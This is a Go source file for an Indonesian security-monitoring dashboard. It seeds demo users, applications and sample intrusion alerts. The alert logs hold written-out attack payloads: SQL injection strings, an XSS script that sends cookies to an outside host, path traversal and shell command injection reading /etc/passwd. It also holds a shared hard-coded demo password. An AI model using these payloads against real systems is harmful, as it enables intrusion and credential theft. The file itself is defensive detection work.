package main

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"log"
	"os"
	"sort"
	"strings"
	"sync"
	"time"
)

// Store memegang data di memori dan menyimpannya ke PostgreSQL atau file JSON (persist.go)
// setiap kali ada perubahan, sehingga data tetap ada saat server di-restart.
type Store struct {
	mu            sync.RWMutex
	users         []*User
	sessions      map[string]*Session // hash token -> sesi
	auditLog      []AuditEntry
	auditSeq      int
	userSeq       int
	dirty         bool // ada perubahan yang belum disimpan ke file
	apps          []*Application
	alerts        []*Alert
	notifications []*Notification
	exports       []ExportEntry
	traffic       []int          // event per jam, 24 bucket (normal + anomali)
	anomaly       []int          // event anomali (terdeteksi serangan) per jam
	classBase     map[string]int // klasifikasi historis (24 jam)
	high24h       int
	eventsGrowth  string
	report        ReportSummary
	det           *detector     // state aturan berbasis waktu (brute force, flooding)
	events        []EventRecord // log event ternormalisasi (BE-04)
	eventSeq      int
	alertSeq      int
	llm           LLMConfig
	evaluation    *Evaluation // hasil evaluasi model terakhir (LLM-04)
	box           *secretBox
	dataDir       string
	db            storage

	// Konfigurasi notifikasi (notify.go)
	channels     []*Channel
	tg           TelegramConfig
	smtp         SMTPConfig
	recipients   []*Recipient
	deliveries   []*Delivery
	recipientSeq int
	deliverySeq  int
}

var severities = []string{"Kritis", "Tinggi", "Sedang", "Rendah"}
var dashboardTypes = []string{"SQL Injection", "XSS", "Brute Force", "Lainnya"}

// Warna donut klasifikasi: ungu dan kuning seperti referensi desain (bukan warna tingkat bahaya)
var classColors = map[string]string{"SQL Injection": "#8b5cf6", "XSS": "#c4b5fd", "Brute Force": "#facc15", "Lainnya": "#6b6b76"}

func randomHex(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

func newAPIKey() string { return "sbr_live_" + randomHex(8) }

var bulan = []string{"Jan", "Feb", "Mar", "Apr", "Mei", "Jun", "Jul", "Agu", "Sep", "Okt", "Nov", "Des"}

func formatDate(t time.Time) string {
	return fmt.Sprintf("%d %s %d", t.Day(), bulan[t.Month()-1], t.Year())
}

// NewStore memuat database dari dataDir. Bila file database belum ada, data awal (seed)
// dibuat lalu langsung disimpan.
func NewStore(dataDir string) (*Store, error) {
	if err := os.MkdirAll(dataDir, 0o700); err != nil {
		return nil, err
	}
	box, err := loadSecretBox(dataDir)
	if err != nil {
		return nil, err
	}
	s := seedStore()
	s.box, s.dataDir = box, dataDir
	s.llm = LLMConfig{URL: envOr("SIBERSENTRI_LLM_URL", "http://127.0.0.1:11434"), Model: envOr("SIBERSENTRI_LLM_MODEL", "qwen2.5:3b")}
	s.llm.Enabled = os.Getenv("SIBERSENTRI_LLM_URL") != ""
	file := newFileStorage(dataDir)
	s.db = file
	if url := os.Getenv("SIBERSENTRI_DATABASE_URL"); url != "" {
		pg, err := openPostgres(url)
		if err != nil {
			return nil, err
		}
		s.db = pg
	}
	log.Printf("penyimpanan: %s", s.db.name())

	snap, err := s.db.load()
	if err != nil {
		return nil, err
	}
	if snap == nil && s.db != storage(file) {
		// Database baru: pindahkan data dari file JSON lama bila ada.
		if snap, err = file.load(); err != nil {
			return nil, err
		}
		if snap != nil {
			log.Printf("memindahkan data dari %s ke %s", file.path, s.db.name())
		}
	}
	if snap != nil {
		if err := s.restore(*snap); err != nil {
			return nil, err
		}
	}
	if snap == nil || s.db != storage(file) {
		if err := s.saveNow(); err != nil {
			return nil, err
		}
	}
	go s.autosave()
	return s, nil
}

func seedStore() *Store {
	s := &Store{
		sessions: map[string]*Session{},
		traffic:  []int{22, 18, 14, 12, 11, 12, 15, 22, 34, 52, 68, 76, 72, 70, 74, 78, 80, 75, 70, 64, 60, 57, 58, 96},
		// Lonjakan anomali di jam-jam alert contoh (07:48, 08:30, 09:xx, 10:xx)
		anomaly:      []int{1, 0, 0, 1, 0, 0, 1, 14, 9, 18, 27, 6, 3, 2, 1, 2, 3, 1, 2, 1, 2, 1, 2, 31},
		classBase:    map[string]int{"SQL Injection": 150, "XSS": 100, "Brute Force": 70, "Lainnya": 30},
		high24h:      12,
		eventsGrowth: "+12% dari kemarin",
		det:          newDetector(),
		alertSeq:     1100,
	}

	// Akun awal. Password demo sama untuk kedua akun dan disimpan sebagai hash.
	created := formatDate(time.Now())
	s.users = []*User{
		{ID: "usr-1", Name: "Raka Pratama", Role: RoleAdmin, Email: "raka@perusahaan.com", Active: true, CreatedAt: created, LastLogin: "-", PasswordHash: hashPassword("password123")},
		{ID: "usr-2", Name: "Dina Lestari", Role: RoleAnalis, Email: "dina@perusahaan.com", Active: true, CreatedAt: created, LastLogin: "-", PasswordHash: hashPassword("password123")},
	}
	s.userSeq = len(s.users)

	dbHosts := map[string]string{"erp": "10.0.0.21:5432", "website": "10.0.0.35:3306", "gudang": "10.0.0.40:5432"}
	mk := func(id, name, desc, method string, connected bool, last string, events int) *Application {
		a := &Application{ID: id, Name: name, Desc: desc, Method: method, Connected: connected, LastEvent: last,
			EventsToday: events, Endpoint: "/api/events/" + id, CreatedAt: "3 Nov 2026"}
		if method == "worker" {
			a.DBHost, a.DBTable = dbHosts[id], "audit_log"
		}
		a.setAPIKey(newAPIKey())
		return a
	}
	s.apps = []*Application{
		mk("hris", "HRIS", "Sistem kepegawaian", "webhook", true, "10:42", 412),
		mk("portal", "Portal Pelanggan", "Layanan pelanggan", "webhook", true, "10:37", 318),
		mk("erp", "ERP Keuangan", "Keuangan dan akuntansi", "worker", true, "10:21", 244),
		mk("website", "Website Perusahaan", "Situs publik", "worker", false, "08:02", 120),
		mk("gudang", "Aplikasi Gudang", "Pergudangan", "worker", true, "09:12", 110),
		mk("antrean", "Sistem Antrean", "Layanan antrean", "webhook", true, "10:30", 80),
	}
	// Kunci khusus untuk HRIS agar mudah dicoba dengan curl
	s.apps[0].setAPIKey("sbr_demo_hris")

	day := time.Date(2026, 11, 19, 0, 0, 0, 0, time.Local)
	at := func(hm string) time.Time {
		t, _ := time.ParseInLocation("15:04", hm, time.Local)
		return day.Add(time.Duration(t.Hour())*time.Hour + time.Duration(t.Minute())*time.Minute)
	}
	add := func(a Alert) {
		a.CreatedAt = at(a.Time)
		a.Date = formatDate(a.CreatedAt)
		a.Guide = guideFor(a.Type, a.IP, a.Endpoint)
		a.Checked = make([]bool, len(a.Guide))
		a.RiskScore = riskScore(a.Severity, a.Confidence)
		a.Engine = engineRules
		if a.Status == "Ditangani" {
			for i := range a.Checked {
				a.Checked[i] = true
			}
		}
		s.alerts = append(s.alerts, &a)
	}

	add(Alert{ID: "ALR-1042", Time: "10:42", App: "HRIS", AppID: "hris", Type: "SQL Injection", IP: "203.0.113.14", Severity: "Kritis", Status: "Baru", Endpoint: "/api/employee/search", Requests: "37 dalam 2 menit", Confidence: "Tinggi",
		Reason: "Parameter pencarian memuat pola query SQL yang tidak lazim dan dikirim berulang dari satu alamat IP dalam waktu singkat.",
		Log:    []LogLine{{T: "10:42:11", Text: "POST /api/employee/search  from 203.0.113.14"}, {Text: "payload: id=1' OR '1'='1' --", Danger: true}, {T: "10:42:12", Text: "response 200  (data dikembalikan)", Muted: true}}})
	add(Alert{ID: "ALR-1037", Time: "10:37", App: "Portal Pelanggan", AppID: "portal", Type: "Brute Force", IP: "198.51.100.7", Severity: "Tinggi", Status: "Baru", Endpoint: "/login", Requests: "214 dalam 5 menit", Confidence: "Tinggi",
		Reason: "Ratusan percobaan login gagal ke beberapa akun berbeda dari satu alamat IP dalam waktu singkat.",
		Log:    []LogLine{{T: "10:37:02", Text: "POST /login  from 198.51.100.7  user=admin"}, {Text: "response 401  (password salah) x214", Danger: true}}})
	add(Alert{ID: "ALR-1021", Time: "10:21", App: "ERP Keuangan", AppID: "erp", Type: "XSS", IP: "203.0.113.52", Severity: "Sedang", Status: "Baru", Endpoint: "/invoice/note", Requests: "3 dalam 1 menit", Confidence: "Sedang",
		Reason: "Field catatan invoice berisi tag script yang biasa dipakai untuk menyisipkan JavaScript.",
		Log:    []LogLine{{T: "10:21:40", Text: "POST /invoice/note  from 203.0.113.52"}, {Text: `payload: note=<script>fetch("//x.io?c="+document.cookie)</script>`, Danger: true}}})
	add(Alert{ID: "ALR-0958", Time: "09:58", App: "Website Perusahaan", AppID: "website", Type: "Brute Force", IP: "192.0.2.33", Severity: "Rendah", Status: "Baru", Endpoint: "/wp-login.php", Requests: "18 dalam 10 menit", Confidence: "Sedang",
		Reason: "Percobaan login berulang dengan jeda teratur, pola khas bot pemindai.",
		Log:    []LogLine{{T: "09:58:20", Text: "POST /wp-login.php  from 192.0.2.33"}, {Text: "response 401 x18", Danger: true}}})
	add(Alert{ID: "ALR-0940", Time: "09:40", App: "HRIS", AppID: "hris", Type: "SQL Injection", IP: "198.51.100.91", Severity: "Tinggi", Status: "Ditangani", Endpoint: "/api/leave/list", Requests: "12 dalam 1 menit", Confidence: "Tinggi",
		Reason: "Parameter filter memuat UNION SELECT yang tidak pernah dipakai aplikasi secara normal.", Note: "IP diblokir, endpoint sudah memakai query terparameter.",
		Log: []LogLine{{T: "09:40:05", Text: "GET /api/leave/list?dept=1 UNION SELECT * FROM users  from 198.51.100.91", Danger: true}, {T: "09:40:05", Text: "response 500", Muted: true}}})
	add(Alert{ID: "ALR-0912", Time: "09:12", App: "Aplikasi Gudang", AppID: "gudang", Type: "XSS", IP: "203.0.113.8", Severity: "Sedang", Status: "Baru", Endpoint: "/item/search", Requests: "5 dalam 2 menit", Confidence: "Sedang",
		Reason: "Kata kunci pencarian berisi atribut event HTML (onerror) yang menjalankan skrip.",
		Log:    []LogLine{{T: "09:12:33", Text: "GET /item/search?q=<img src=x onerror=alert(1)>  from 203.0.113.8", Danger: true}}})
	add(Alert{ID: "ALR-0855", Time: "08:55", App: "Portal Pelanggan", AppID: "portal", Type: "Brute Force", IP: "192.0.2.101", Severity: "Rendah", Status: "Diabaikan", Endpoint: "/login", Requests: "9 dalam 10 menit", Confidence: "Rendah",
		Reason: "Beberapa login gagal berurutan, kemungkinan pengguna lupa password.",
		Log:    []LogLine{{T: "08:55:10", Text: "POST /login  from 192.0.2.101  user=sinta"}, {Text: "response 401 x9", Muted: true}}})
	add(Alert{ID: "ALR-0830", Time: "08:30", App: "ERP Keuangan", AppID: "erp", Type: "SQL Injection", IP: "198.51.100.23", Severity: "Kritis", Status: "Baru", Endpoint: "/report/export", Requests: "21 dalam 3 menit", Confidence: "Tinggi",
		Reason: "Parameter periode laporan berisi perintah SLEEP() yang menandakan percobaan time-based SQL injection.",
		Log:    []LogLine{{T: "08:30:44", Text: "GET /report/export?month=11' AND SLEEP(5)--  from 198.51.100.23", Danger: true}, {T: "08:30:49", Text: "response 200  (5.02 s)", Muted: true}}})
	add(Alert{ID: "ALR-0748", Time: "07:48", App: "Sistem Antrean", AppID: "antrean", Type: "SQL Injection", IP: "203.0.113.77", Severity: "Kritis", Status: "Baru", Endpoint: "/api/queue/status", Requests: "44 dalam 4 menit", Confidence: "Tinggi",
		Reason: "Nomor antrean diisi dengan UNION SELECT yang mencoba membaca tabel pengguna.",
		Log:    []LogLine{{T: "07:48:02", Text: "GET /api/queue/status?no=1 UNION SELECT username,password FROM users  from 203.0.113.77", Danger: true}, {T: "07:48:02", Text: "response 200", Muted: true}}})

	// Jenis serangan tambahan (masukan usability testing P2)
	add(Alert{ID: "ALR-1015", Time: "10:15", App: "Portal Pelanggan", AppID: "portal", Type: "Credential Stuffing", IP: "198.51.100.150", Severity: "Tinggi", Status: "Baru", Endpoint: "/login", Requests: "126 dalam 6 menit", Confidence: "Tinggi",
		Reason: "126 login gagal ke 87 akun berbeda dari satu IP, pola khas penggunaan daftar email dan password yang bocor.",
		Log:    []LogLine{{T: "10:15:02", Text: "POST /login  from 198.51.100.150  user=andi@mail.com"}, {T: "10:15:03", Text: "POST /login  from 198.51.100.150  user=sari@mail.com"}, {Text: "response 401 x126 (87 akun berbeda)", Danger: true}}})
	add(Alert{ID: "ALR-1003", Time: "10:03", App: "HRIS", AppID: "hris", Type: "Path Traversal", IP: "203.0.113.61", Severity: "Tinggi", Status: "Baru", Endpoint: "/api/document/download", Requests: "8 dalam 1 menit", Confidence: "Tinggi",
		Reason: "Parameter nama file berisi ../ berulang untuk membaca file sistem di luar folder dokumen.",
		Log:    []LogLine{{T: "10:03:17", Text: "GET /api/document/download?file=../../../../etc/passwd  from 203.0.113.61", Danger: true}, {T: "10:03:17", Text: "response 403", Muted: true}}})
	add(Alert{ID: "ALR-0925", Time: "09:25", App: "ERP Keuangan", AppID: "erp", Type: "Command Injection", IP: "192.0.2.77", Severity: "Tinggi", Status: "Ditangani", Endpoint: "/tools/ping", Requests: "4 dalam 2 menit", Confidence: "Tinggi",
		Reason: "Field alamat host disisipi perintah shell setelah tanda titik koma.", Note: "Fitur ping dinonaktifkan, IP diblokir.",
		Log: []LogLine{{T: "09:25:40", Text: "POST /tools/ping  from 192.0.2.77"}, {Text: "payload: host=10.0.0.1; cat /etc/passwd", Danger: true}, {T: "09:25:41", Text: "response 500", Muted: true}}})
	add(Alert{ID: "ALR-0902", Time: "09:02", App: "Sistem Antrean", AppID: "antrean", Type: "Request Flooding", IP: "198.51.100.240", Severity: "Sedang", Status: "Baru", Endpoint: "/api/queue/take", Requests: "1.240 dalam 1 menit", Confidence: "Sedang",
		Reason: "Lonjakan request ambil nomor antrean dari satu IP, jauh di atas pola normal (sekitar 3 request per menit).",
		Log:    []LogLine{{T: "09:02:00", Text: "POST /api/queue/take  from 198.51.100.240"}, {Text: "1.240 request dalam 60 detik", Danger: true}, {Text: "response 429 setelah request ke-300", Muted: true}}})
	add(Alert{ID: "ALR-0755", Time: "07:55", App: "Website Perusahaan", AppID: "website", Type: "Akses Tidak Sah", IP: "192.0.2.14", Severity: "Sedang", Status: "Baru", Endpoint: "/.env", Requests: "6 dalam 1 menit", Confidence: "Tinggi",
		Reason: "Pemindaian file konfigurasi (.env, .git/config) yang dapat membocorkan password database.",
		Log:    []LogLine{{T: "07:55:31", Text: "GET /.env  from 192.0.2.14", Danger: true}, {T: "07:55:32", Text: "GET /.git/config  from 192.0.2.14", Danger: true}, {Text: "response 403", Muted: true}}})

	now := time.Now()
	s.notifications = []*Notification{
		{AlertID: "ALR-1042", Title: "Alert Kritis: SQL Injection", App: "HRIS", Severity: "Kritis", CreatedAt: now.Add(-2 * time.Minute)},
		{AlertID: "ALR-1037", Title: "Alert Tinggi: Brute Force", App: "Portal Pelanggan", Severity: "Tinggi", CreatedAt: now.Add(-7 * time.Minute)},
		{AlertID: "ALR-1021", Title: "Alert Sedang: XSS", App: "ERP Keuangan", Severity: "Sedang", CreatedAt: now.Add(-23 * time.Minute)},
	}

	s.exports = []ExportEntry{
		{File: "laporan-umum-nov-2026.pdf", Kind: "Umum", Period: "1 – 15 Nov 2026", App: "Semua aplikasi", Format: "PDF", Created: "16 Nov 2026"},
		{File: "laporan-rinci-okt-2026.pdf", Kind: "Rinci", Period: "1 – 31 Okt 2026", App: "Semua aplikasi", Format: "PDF", Created: "01 Nov 2026"},
	}

	s.report = ReportSummary{
		Period: "1 – 19 Nov 2026", App: "Semua aplikasi", TotalEvents: 18420, TotalAlerts: 350,
		BySeverity: map[string]int{"Kritis": 3, "Tinggi": 41, "Sedang": 140, "Rendah": 166},
		ByType: []TypeSummary{
			{Type: "SQL Injection", Total: 150, Kritis: 3, Tinggi: 21},
			{Type: "XSS", Total: 100, Kritis: 0, Tinggi: 8},
			{Type: "Brute Force", Total: 55, Kritis: 0, Tinggi: 8},
			{Type: "Credential Stuffing", Total: 15, Kritis: 0, Tinggi: 2},
			{Type: "Path Traversal", Total: 12, Kritis: 0, Tinggi: 1},
			{Type: "Akses Tidak Sah", Total: 7, Kritis: 0, Tinggi: 0},
			{Type: "Command Injection", Total: 6, Kritis: 0, Tinggi: 1},
			{Type: "Request Flooding", Total: 5, Kritis: 0, Tinggi: 0},
		},
		TopEndpoints: []EndpointSummary{
			{Endpoint: "/login", App: "Portal Pelanggan", AppID: "portal", Total: 58, Types: []string{"Brute Force", "Credential Stuffing"}, Highest: "Tinggi", Last: "19 Nov 10:37"},
			{Endpoint: "/api/employee/search", App: "HRIS", AppID: "hris", Total: 46, Types: []string{"SQL Injection"}, Highest: "Kritis", Last: "19 Nov 10:42"},
			{Endpoint: "/invoice/note", App: "ERP Keuangan", AppID: "erp", Total: 38, Types: []string{"XSS"}, Highest: "Sedang", Last: "19 Nov 10:21"},
			{Endpoint: "/api/queue/status", App: "Sistem Antrean", AppID: "antrean", Total: 31, Types: []string{"SQL Injection"}, Highest: "Kritis", Last: "19 Nov 07:48"},
			{Endpoint: "/item/search", App: "Aplikasi Gudang", AppID: "gudang", Total: 29, Types: []string{"XSS", "SQL Injection"}, Highest: "Sedang", Last: "19 Nov 09:12"},
			{Endpoint: "/report/export", App: "ERP Keuangan", AppID: "erp", Total: 24, Types: []string{"SQL Injection"}, Highest: "Kritis", Last: "19 Nov 08:30"},
			{Endpoint: "/wp-login.php", App: "Website Perusahaan", AppID: "website", Total: 19, Types: []string{"Brute Force"}, Highest: "Rendah", Last: "19 Nov 09:58"},
			{Endpoint: "/api/document/download", App: "HRIS", AppID: "hris", Total: 12, Types: []string{"Path Traversal"}, Highest: "Tinggi", Last: "19 Nov 10:03"},
			{Endpoint: "/.env", App: "Website Perusahaan", AppID: "website", Total: 7, Types: []string{"Akses Tidak Sah"}, Highest: "Sedang", Last: "19 Nov 07:55"},
			{Endpoint: "/tools/ping", App: "ERP Keuangan", AppID: "erp", Total: 6, Types: []string{"Command Injection"}, Highest: "Tinggi", Last: "19 Nov 09:25"},
			{Endpoint: "/api/queue/take", App: "Sistem Antrean", AppID: "antrean", Total: 5, Types: []string{"Request Flooding"}, Highest: "Sedang", Last: "19 Nov 09:02"},
		},
	}
	s.seedNotify()
	return s
}

func (s *Store) userByEmail(email string) *User {
	for _, u := range s.users {
		if strings.EqualFold(u.Email, email) {
			return u
		}
	}
	return nil
}

func (s *Store) userByID(id string) *User {
	for _, u := range s.users {
		if u.ID == id {
			return u
		}
	}
	return nil
}

func (s *Store) appByID(id string) *Application {
	for _, a := range s.apps {
		if a.ID == id {
			return a
		}
	}
	return nil
}

func (s *Store) alertByID(id string) *Alert {
	for _, a := range s.alerts {
		if a.ID == id {
			return a
		}
	}
	return nil
}

func (s *Store) sortedAlerts() []*Alert {
	out := append([]*Alert(nil), s.alerts...)
	sort.SliceStable(out, func(i, j int) bool { return out[i].CreatedAt.After(out[j].CreatedAt) })
	return out
}

func agoText(t time.Time) string {
	d := time.Since(t)
	switch {
	case d < time.Minute:
		return "baru saja"
	case d < time.Hour:
		return fmt.Sprintf("%d menit lalu", int(d.Minutes()))
	case d < 24*time.Hour:
		return fmt.Sprintf("%d jam lalu", int(d.Hours()))
	default:
		return fmt.Sprintf("%d hari lalu", int(d.Hours()/24))
	}
}
